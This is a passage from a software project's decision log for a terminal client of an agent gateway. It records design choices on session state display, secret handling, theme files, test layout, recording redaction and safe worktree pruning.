**Rejected alternatives.** A client-side queue that holds prompts until the turn ends: it hides
what Hermes holds and breaks other clients' view. Cancelling and resubmitting: two writes, with a
window in which the prompt is neither queued nor running. Interrupting on Enter: it stops work the
developer did not ask to stop.

**Revisit when.** Hermes adds a reorder verb, or the operator rejects reorder by re-admission (then
moves and send-now of a non-head row are dropped and edits stay at the back).
## 2026-10-24 — Hermes runs its session commands; Talaria draws the standing state

**Decision.** For #236, `/plan`, `/goal`, `/loop`, `/yolo`, `/fast` and the other session
commands stay on Hermes's `slash.exec` path, and Talaria never parses their reply text for state.
The goal, loop and heartbeat rows come from one `session.control.read` per attach plus every
`session.control.update`; the YOLO and fast rows come from `config.get` with keys `yolo` and
`fast`, read at each attach and again after a `/yolo` or `/fast` that ran. Talaria never calls
`session.automation`, `session.control` or `config.set`. The reducer in
`crates/talaria-core/src/automation/` is pure: the app passes the wall clock in, and a countdown
wakes the app only when its text changes.

**Row layout.** The rows copy Hermes's terminal interface (`goalStatus.ts`, `loopStatus.ts`) with
three deliberate differences. Cadences use Hermes's `format_interval` wording (`every 1h30m`), the
wording of Hermes's own replies, where the terminal interface writes `every 90m`. A parked goal
shows time left (`12m left`) instead of a clock time, because the pure core has no time zone. A
heartbeat row and a modes row are added. Done goals and loops are hidden; their verdicts are in
the transcript. A goal observed as active or paused now gets a lasting completion notice from
the next final snapshot's `last_verdict`, `last_reason` and turn counts, even if Hermes sends
no status note. Hermes's `✓ Goal achieved:` note and that snapshot share one completion marker:
the first arrival writes the notice, and the other is silent. Already-finished goals at attach
are silent. Other goal notes and loop notices keep their existing behavior.

**Two views of one YOLO value.** This unit draws the YOLO row from its own `config.get yolo`
reads. The status-line unit (#237) reads the same key for its approvals segment; the planning
ruling on #214 gives #237 ownership of that read and has the app feed each of its results to this
unit's state as well. Both show an unknown state rather than a guess while a read is missing.

**Rejected alternatives.** Calling `session.automation`: an accepted call records the caller as
the session's automation driver, and the gateway's own goal judge then skips the session (see
`LEARNINGS.md`, same date). Parsing reply text such as `YOLO mode **ON**`: wording changes with
Hermes's locale files and says nothing about changes made in another window. Polling the
snapshot: Hermes pushes an update after every change, as its own clients rely on.

**Revisit when.** Hermes publishes a mode-change event for `yolo` and `fast` (the reads after a
command could then go), or #237 lands and the app feeds its `config.get yolo` results here.

### /bg keeps Hermes's meaning

**Decision.** `/bg` and `/background` ask Hermes to run a fresh side agent and show its result in
this window. They do not detach the current session. **Rejected.** Copying Claude Code's different
meaning would change the established Hermes command. **Revisit when.** The operator changes it.

### Killing a process needs a second key press

**Decision.** The process overlay requires a second `x` or `S` within three seconds, bound to the
same process or stop action. **Rejected.** Immediate deletion makes an accidental key destructive.
**Revisit when.** Operators find confirmation too slow for regular use.

### Background answers no Talaria received are not recovered

**Decision.** Answers are shown when received live or replayed; a result that reaches no Talaria
and is absent from replay is not recovered on the next launch. **Rejected.** Reading the side
agent's stored session would introduce out-of-order answers and depend on unverified listing
visibility. **Revisit when.** Hermes provides a result-recovery interface or the operator requests it.

### Configuration uses a small HTTP adapter alongside the session connection

**Decision.** Use the pinned `hyper` HTTP client with Tokio I/O for the gateway's configuration routes. Discover the loopback endpoint without starting the gateway, mint a fresh native HTTP ticket for every attempt, and open one connection per attempt with connection close. Keep the adapter in `hermes-client`, effects in the application, and schema state independent of transport and terminal libraries.

**Rationale.** At the pinned Hermes revision the configuration schema, defaults, raw read, and deep-merge write are dashboard HTTP routes. The session socket's configuration calls do not provide that contract. The small adapter makes connection lifetime, permitted headers, response size, retry rules, and uncertain write outcomes explicit without a pooled HTTP client, TLS, proxy discovery, or a new domain dependency.

**Rejected.** Reconstructing the schema from socket calls loses the gateway's schema contract; using a general pooled client adds behavior these local routes do not need. **Revisit when.** Hermes exposes an equivalent session protocol or the gateway requires remote HTTP transport.

### Secret editors reveal with a modifier so every printable character remains editable

**Decision.** Plain `r` inserts text in a settings editor. Alt+R reveals the current secret editor value once, with a visible hint; the next key or the ten-second timer hides it. Browsing keeps its rebindable reveal action. **Rationale.** The editor must accept every printable character while still providing the same temporary reveal as browsing. **Revisit when.** The operator changes the editor's fixed controls.
## 2026-10-27 — MCP secrets stay outside the reducer

**Decision.** The terminal owns reusable secret fields indexed by a slot. The reducer sees only
whether a slot is empty. The executor takes a zeroizing copy for the one effect that needs it.
Browser opening and clipboard writes remain explicit terminal-side effects; device sign-in and
catalogue installation commands are displayed or copied, never run.
**Rejected.** Putting values into a server's configuration or an application input would expose
them to ordinary state inspection and persistence. **Revisit when.** Hermes provides a replacement
secret-entry protocol that retains these boundaries.

### Capabilities keeps generated requests with narrow typed responses

**Decision.** Local native method markers reuse the generated plugin method names and parameter types, with lenient typed response projections for the fields the capabilities view consumes. Calls retain explicit deadlines and the native typed client path. Generated files and the RPC client remain unchanged.

**Rationale.** The view must handle a missing plugin key as read-only and a missing catalog commit hash as unknown. The generated result types require those fields and unrelated filesystem metadata. A response projection satisfies those display rules while discarding paths and secret setting values before application state receives them. **Rejected.** Untyped calls, changing the generated contract, or padding replies with invented metadata. **Revisit when.** The published schema makes these fields optional.

### Deferred activation kinds use deterministic map order

**Decision.** Keep deferred activation kinds in a `BTreeMap` and display them in sorted kind order. Keep the workspace JSON feature set unchanged. **Rationale.** Reply object order carries no activation semantics. Enabling global insertion ordering enlarges every JSON value and pushes the existing client error type over the lint size limit. **Revisit when.** The gateway specifies a meaningful activation order.

### Memory writes are checked by reading their resulting state

**Decision.** Memory provider switching, field saves, built-in file deletion and curator pause
changes read their result back. A connection loss after sending does not trigger a resend.
Provider activation and deletion require a confirmation with Cancel selected; scheduled curator
pause and resume are deliberate single actions. Curator runs first check the gateway's current
process, then follow one process identity with a bounded poll count.

**Rationale.** At the pinned Hermes revision, saving plain provider settings writes visible
defaults before testing readiness and can return a refusal after persisting data. The action
runner can replace a running process handle when another run starts. An HTTP response alone
cannot prove the resulting field values, provider activation, or the identity of a followed run.
**Rejected.** Trusting submitted values as saved state or retrying uncertain mutations.
**Revisit when.** Hermes exposes transactional writes and stable per-run action identifiers.

### Status effort reflects catalogue and session information

**Decision.** Show the requested effort with `(not offered)` when the foreground provider and
model's catalogue row offers no levels, except for `none`. Otherwise show the provider-adjusted
level after an arrow when Hermes reports a different one. The marker wins over the arrow. Read the
catalogue once without refresh when effort arrives and none is held; a missing route or failed read
leaves the level unqualified. Clear a stored provider level when an effort change has no new one.
**Rationale.** At the pinned Hermes revision, session information clamps to a provider vocabulary
without proving what an individual request carried; provider profiles can also differ on whether
they send effort for models without levels. **Revisit when.** Hermes reports the effort each request
carried, or forwards the effort levels a model supports.

## 2026-11-04 — Strict native theme files

**Decision.** A theme file is a version-one TOML document with twelve palette slots, fourteen
semantic roles and the study's 323 named elements, including thirty reserved picker names.
Inheritance accepts only the complete `terminal`, `dark` and `light` bases. The file reader,
strict parser and catalogue live in `talaria-app`; terminal styles, layering, field sources and
contrast diagnostics live in `talaria-tui`. Separate file reports and a wrapper resolver preserve
the existing `ThemeReport`, `ThemeInputs` and no-file presentation contracts. File changes are
applied atomically through application effects and the event channel.

The composer has one active frame, so it uses `composer.border.focused`, making the accepted
minimal example visible. The other composer border token remains available to future views.
Every field of today's five theme surfaces has an explicit binding. Backgrounds resolve for
inspection but are removed when binding those inline surfaces. Each family uses `background`
for transcript, composer, status, tool, diff and workspace; all other families use `surface`.
The seventeen catalogue elements with role `border` are structural marks; no additions are made.

The explicit base palettes are:

| Slot | Dark | Light |
| --- | --- | --- |
| background | `#101014` | `#ffffff` |
| surface | `#202024` | `#f0f0f0` |
| foreground | `#f4f4f4` | `#161616` |
| muted | `#c4c4c4` | `#484848` |
| disabled | `#a8a8a8` | `#606060` |
| border | `#a0a0a0` | `#707070` |
| primary | `#aaccff` | `#174a8b` |
| accent | `#80dcff` | `#005b70` |
| success | `#a0e0a0` | `#236624` |
| warning | `#ffe080` | `#714b00` |
| error | `#ffa0a0` | `#9b2424` |
| attention | `#ffe080` | `#714b00` |

Against both area backgrounds, ordinary colours meet 4.5:1 and borders meet 3:1. An inline
terminal with a different trusted background is measured separately. Selection/focus elements
outside today's bound inline fields are measured as the catalogue's paired colours. ANSI palette colours and
untrusted terminal defaults remain unknown; authored colours are never lifted.

**Rejected.** File inheritance chains, executable expressions, editor-theme import, silent
unknown-key acceptance, background painting in native scrollback and edits to Hermes files.
They add ambiguity, security exposure or behaviour outside appearance. **Revisit when.** The
catalogue needs a compatible schema extension, the picker names are finalized, or measured use
justifies an offline import tool. File watching was deferred here;
[a key press looks at the file](#a-key-press-looks-at-the-theme-file-and-default-is-the-one-mark-beside-a-badge) since 2026-12-28.

### Work panel keeps the last finished goal

**Decision.** Keep a finished goal and its explicit verdict in the focused session's work panel
until a new goal appears or the session changes. Missing verdicts are pending or unknown; a
checklist or child completion does not imply success. The fleet queue supplies waiting requests,
while child model names come from the child records and child effort stays unknown.
**Rationale.** A goal can leave the next control snapshot, and child defaults are not evidence of
the settings a particular child used. **Revisit when.** Hermes reports per-child effort or an
explicit lifecycle for retained goal results.

## 2026-10-28 — Workflow concurrency default proposed, awaiting the operator

Replaced by the entry titled "Workflow width default".

**Decision.** Proposed, awaiting the operator: use a shared connection and a default
`max_in_flight` of 1, with approximately 1.1 MB per session from A-shared-1.
**Rationale.** Neither topology met the contiguous health rule at width 10 in the live
fixture measurement. Shared width 1 met it; per-session width 1 failed foreground latency.
**Revisit when.** The operator approves the default or a new measurement on the intended
machine supports another value. The C tool observation and the real-provider error also
need investigation before drawing broader conclusions.

## 2026-11-04 — Use batch Hermes audio relay first

**Decision.** Client voice uses the profile-scoped HTTP transcription and speech
endpoints first. Local capture and playback use configured subprocesses; streaming
and provider-direct access remain separate work.

**Rationale.** The pinned Hermes contract supports both batch endpoints without
putting provider keys in Talaria. Batch requests have their own audio-sized limits
and deadlines rather than changing the limits used by other remote requests.

## 2026-11-05 — Bind fleet speech to its recorded target

**Decision.** Bind a fleet voice transcript to the selected row and keep it in that
row's editor until Enter. Spoken notifications use the existing attention gates.

**Rationale.** Selection can change while transcription is running, and a permission
answer must remain an explicit operator action.

The terminal service exposes a read-only blocked-state check for the last check
before a voice reply. The ACP answer result carries its row key back to the editor
so a refusal keeps the original draft and routing identity.
### Skills and hub search counts

**Decision.** Label the Skills tab with its installed count and put the enabled count in its
footer, keeping the tab row compact. Request up to 50 hub search items and show the number
fetched from sources before deduplication beside the number shown. If source counts are absent,
show only the number shown. Fetched counts are not match totals.
**Revisit when.** Hermes returns a true match total for search.

### The optional menu reuses existing actions

**Decision.** The menu groups Sessions, Fleet and attention under Session; model and effort
under Model; panel, bar, tasks, agents and transcript under View; recording and read-aloud
under Voice; settings, providers, MCP servers and profiles under Settings; and the gateway
health check under Help. Disabled actions give their existing refusal reason. The bar and
panel preferences are independent, and a temporary menu does not save a preference.
**Revisit when.** Existing action availability or the workspace layout changes.

## 2026-11-05 — Route every view through the theme catalogue

**Decision.** Keep the original per-view palettes in `theme/legacy.rs`. An inactive
`ViewStyles` preserves them exactly; an explicitly selected file supplies typed catalogue
tokens and frame presets. The existing 323 tokens cover this sweep, so no token is added.
`Theme` retains the immutable view context, and renderers pass it explicitly, including
Markdown syntax and retained pager/workspace caches. Public Markdown option and palette
field lists remain compatible.

**Mappings.** Automation uses `automation.*`; background processes use `background.*`;
the checklist and work panel share `work.task.*`. Context categories use
`context.section.*`; subagent rows use `agents.*`; workflow and rewind retain their own
families. Scheduled jobs use `cron.*`, palette provenance uses `palette.origin`, profiles
use `profiles.*`, and review labels use `review.label.*`. Markdown uses `transcript.*`
and `code.syntax.*`; pager chrome uses `pager.*`, and search uses `transcript.search.*`.
Provider, picker, menu and workspace drawing use their corresponding catalogue families.
Connectors retain their existing status-tone mapping. Tool and diff cells retain `tool.*`
and `diff.*` bindings. Normal shell metadata uses `side.metadata`.

**Backgrounds.** A themed overlay or workspace paints its full owned rectangle. Inline
renderers remove backgrounds after applying element styles. Menu painting owns its row
and open dropdown only. Scheduled-job and workflow selection backgrounds remain unchanged
without a file. Colour constraints remove foreground, background and underline colours
without removing attributes or changing glyphs.

**Chrome inventory.** Searching the starting source for literal box-drawing characters and
escaped Unicode found frame/divider sites in background processes, capabilities, composer,
fleet peek, history search, launch dialog, MCP, model roles, picker details, profiles,
review, status and the work panel. Provider cards use a ratatui block. Workflow uses that
shared block vocabulary. These drawing sites now receive the explicit presets. Markdown
rules and table grids remain content and do not use chrome presets. `none` replaces each
decoration with a space; it does not change geometry.

**Scope exceptions.** Narrow forwarding changes in the palette, profiles and capabilities
module exports, composer rendering, status segments, Markdown entry points/cells,
`theme/cells.rs`, and pager state carry the context to existing consumers. The integrated
picker, model-role and fleet modules need the same explicit frame context. They contain
no new interaction or layout behaviour. These adjacent changes are necessary to make the
owned renderers reachable from both the application and the frozen fixtures.

**Rationale.** One explicit appearance context avoids hidden renderer state and keeps the
no-file cell recordings meaningful. Syntax caches retain lexical categories rather than
resolved file colours, and appearance changes invalidate final rendered cell caches.
**Revisit when.** A new independently styled element has no suitable catalogue token.

### Three built-in theme files

**Decision.** Embed Terminal, Ember and Paper as strict theme files. Their identifiers are
reserved; `dark` and `light` remain inheritance bases. Terminal follows the operator's Hermes
skin setting, while Ember and Paper do not. Capture synthetic screens through the real resolver
and renderers, including inline output on both terminal backgrounds.
**Rationale.** The shared parser keeps the built-in and user formats consistent. Paper's disabled
slot is `#716551`, which reaches the required contrast against its surface. **Revisit when.**
The theme format or terminal background handling changes.

## 2026-11-13 — Consolidate integration suites and retain process boundaries

**Decision.** Collect each crate's ordinary integration suites behind
`tests/integration.rs`, keeping the original filenames as modules under
`tests/integration/`. Share test-free helpers with per-fixture state. Keep helper
and fixture paths fixed, and move property-regression files with their source
modules. Keep actively invoked
contract, architecture, documentation, release and live targets standalone.
Also retain suites whose signal handlers or cold syntax-highlighter assertions
depend on a fresh process.

Use `cargo-nextest` for integration execution and instrumented coverage, with
`retries = 0` in `.config/nextest.toml`. Keep the trybuild group serialized and
timing-sensitive cases isolated. Match moved suites by module-qualified test
name, and continue to run documentation tests through Cargo.

**Rationale.** Fewer integration binaries avoid repeated helper compilation and
linking. Consolidation must preserve test discovery, assertions, ignores and
subprocess destinations; a successful exact-filter child can otherwise run zero
tests. Enumerated before/after manifests distinguish namespace changes from
reviewed duplicate removals. A lock cannot reset an initialized global or undo a
registered signal handler.

**Revisit when.** A retained target no longer has an active caller or its process
state can be isolated without weakening its assertions.

## 2026-11-28 — Flight Bundle storage and redaction boundary

The standalone `flight-recorder` crate owns credential redaction and accepts
only redacted payloads into its writer queue. A dependency test keeps terminal,
gateway and other workspace crates out of the recorder so capture and inspection
can share the format across applications.

Events and terminal casts use uncompressed, append-only JSON lines. A reader
can follow an active flight and recover complete records after an interruption.
Screen keyframes are independent gzip files, so compression is confined to
records read as a whole. Whole-stream compression would make a live reader
depend on compressor state. Revisit the format if measured storage pressure
warrants an independently readable block index.

## 2026-12-07 — Bulk worktree prune shows first and is stricter than removing one run's worktrees

**Decision.** `talaria workflow worktrees prune` changes nothing unless `--apply` is given, takes no `--force`, and removes a worktree only when its run's status is `completed`, no runner can be on the run (prune holds `run.lock` itself, and a missing or untestable lock keeps the run), the run finished at least the asked age ago (seven days unless `--older-than` says otherwise), the folder passes the unforced checks of `worktrees remove`, the folder still has the run's own branch checked out, and no saved branch exists for it. The finish time is the later of the journal's `run_finished` time and `outcome.json`'s, and both must be readable and agree that the run completed.

**Why.** One command that covers every run cannot ask a person about each run, so every doubt has to keep the worktree and say why. A preview that is the default makes the destructive form the one that has to be typed. Requiring both finish records means a run with a damaged record is never treated as older than it may be.

**Rejected.** Pruning automatically when a run ends: the worktrees exist to be reviewed after the run. A `--force` for prune: forcing is a decision about one run's work, which `worktrees remove <run> --force` already serves. Pruning failed, aborted or partly failed runs: their worktrees and saved branches are the evidence of what went wrong. Trusting one finish record alone: either can be missing or damaged by itself. Removing a folder an agent switched to another branch, as `worktrees remove` does when that branch is merged: it deletes a branch outside `talaria/wf/<run-id>/`, which a command that covers every run should never do. Keeping every worktree that holds ignored files: build folders are what makes old worktrees large, and the existing check that verifies a build folder before deleting it applies here unchanged.

**Revisit when.** Operators report verified build output they wanted kept, saved branches get a lifetime of their own, or a run status other than `completed` turns out to be safe to prune.

## 2026-12-07 — The admission gate is a field of the run summary, present only while a runner holds the run

**Decision.** `RunSummary` carries `gate`: `paused` while a pause request the runner honours is published, `open` otherwise, and absent (`null` in JSON) when no runner holds or is starting the run. `workflow list` prints `gate paused` after the status and prints nothing for an open gate. `workflow pause` and `workflow unpause` act only on a run a runner holds or is starting; a finished run and a run without a runner are refused, and a request found on a finished run is removed.

**Why.** The gate belongs to a runner: with no runner nothing admits turns, so "open" would be as wrong as "paused". Reading it from the request file keeps one source of truth with the progress view, which writes the same file. A pause left on a run without a runner would be silently dropped, because `workflow resume` clears pause and stop requests before it starts; refusing says so instead.

**Rejected.** A `paused` run status: it would hide whether the run is running, parked or starting, which the commands that act on a run need. A separate status command: the list already is the status view, in text and JSON. Accepting a pause for a run nobody runs, to take effect at the next resume: resume would have to stop clearing requests, which changes what a resume means.

**Revisit when.** A resume is meant to honour a pause published before it, or a per-run status command is added.

## 2026-12-07 — Prune removes a worktree from a set-aside name, and keeps everything where a lock file's identity cannot be proved

**Decision.** `talaria workflow worktrees prune` moves a folder it has judged clean to `.<name>.removing` beside it with `git worktree move`, examines it again there, and removes it only if it is still clean; otherwise it moves the folder back and keeps it. An interrupted prune's set-aside folder is moved back by the next `--apply`. Before each worktree, prune reads the run's journal and `outcome.json` again in full. Where a file has no identity that can be compared (everywhere but Unix), prune cannot tell that the lock file it holds is still the run's, and keeps every worktree. `worktrees remove` for one run is unchanged.

**Why.** `git worktree remove` deletes ignored files without checking them, so the last check has to happen where a save to the folder's path can no longer land. Moving with Git keeps Git's own record of the worktree right at every step, so a crash leaves a folder Git still knows about. Comparing a journal by size and time of change misses a replacement that keeps both, and reading it again costs one more read per worktree. A file that merely exists at the lock's path may be a new lock that a runner holds.

**Rejected.** Checking the folder once more right before `git worktree remove` without moving it: the folder stays reachable while Git deletes it. Deleting only the files the check listed, by hand: it re-implements Git's removal, with its own risks around links and nested folders, for a gap the move already closes for writers that use the path. Applying the set-aside to `worktrees remove` as well: it is a change to a command this work does not own. Opening the lock file on Windows so that it cannot be replaced: the code could not be built or tested here.

**Revisit when.** Talaria is built and tested on Windows, a writer that keeps the folder open turns out to matter in practice, or `worktrees remove` should get the same removal.

## 2026-12-07 — A pause request that cannot be read is reported as an unknown gate, and nothing is read or removed through a link

**Decision.** The gate in a run's summary is `unknown` when `control/pause.json` cannot be read: when it is a link, a folder, a named pipe or larger than a request, or when the control folder is itself a link. The runner holds no turn for such a file, and `pause` and `unpause` fail without touching it. A listing reads only `pause.json`, through a reader that takes regular files of at most 4096 bytes. A pause request left on a run no runner holds is removed while the command holds the run's lock.

**Why.** A reader that cannot read the request does not know what the runner makes of it, and saying `open` would be a guess. Reading every file in the control folder let one odd entry hold a listing up. Holding the run's lock while a stale request is removed means a runner cannot start in that moment, so the request removed is never one that was just published for a new runner.

**Rejected.** Treating an unreadable request as a pause: the runner and its gate would then disagree with every earlier release, and a file nobody can remove through Talaria would hold a run for ever. Removing a link named `pause.json`: unlinking it is harmless, but refusing every link is one rule that is easy to state and to test. Clearing a stale request without the lock: a resume and a second pause could both happen between the check and the removal.

**Revisit when.** The runner should refuse to run with a control folder it cannot trust, or other control requests (`stop.json`, restarts) need the same binding to the run's own folder.

## 2026-12-12 — Read Talaria settings once before dispatch

**Decision.** The binary installs one immutable snapshot before choosing a command. Gateway
selection, recording and the screen share it. Interactive startup saves the original bytes
only when parsing and privacy validation succeeded. Setup reads the latest file for its
Hermes edit and returns the chosen target directly.

**Why.** An editor can save the file while setup is open. The running session must keep its
original privacy settings, and the backup must contain exactly the input that passed validation.
Library callers that install no snapshot can still load settings from a supplied home.

**Rejected.** Independent reads can select different gateways and privacy settings in one
invocation. Serializing the parsed settings loses comments and unknown keys. Reading the file
again before copying it can save an unchecked edit.

**Revisit when.** Talaria supports reloading settings during a session or a setup flow changes
privacy settings that must take effect immediately.
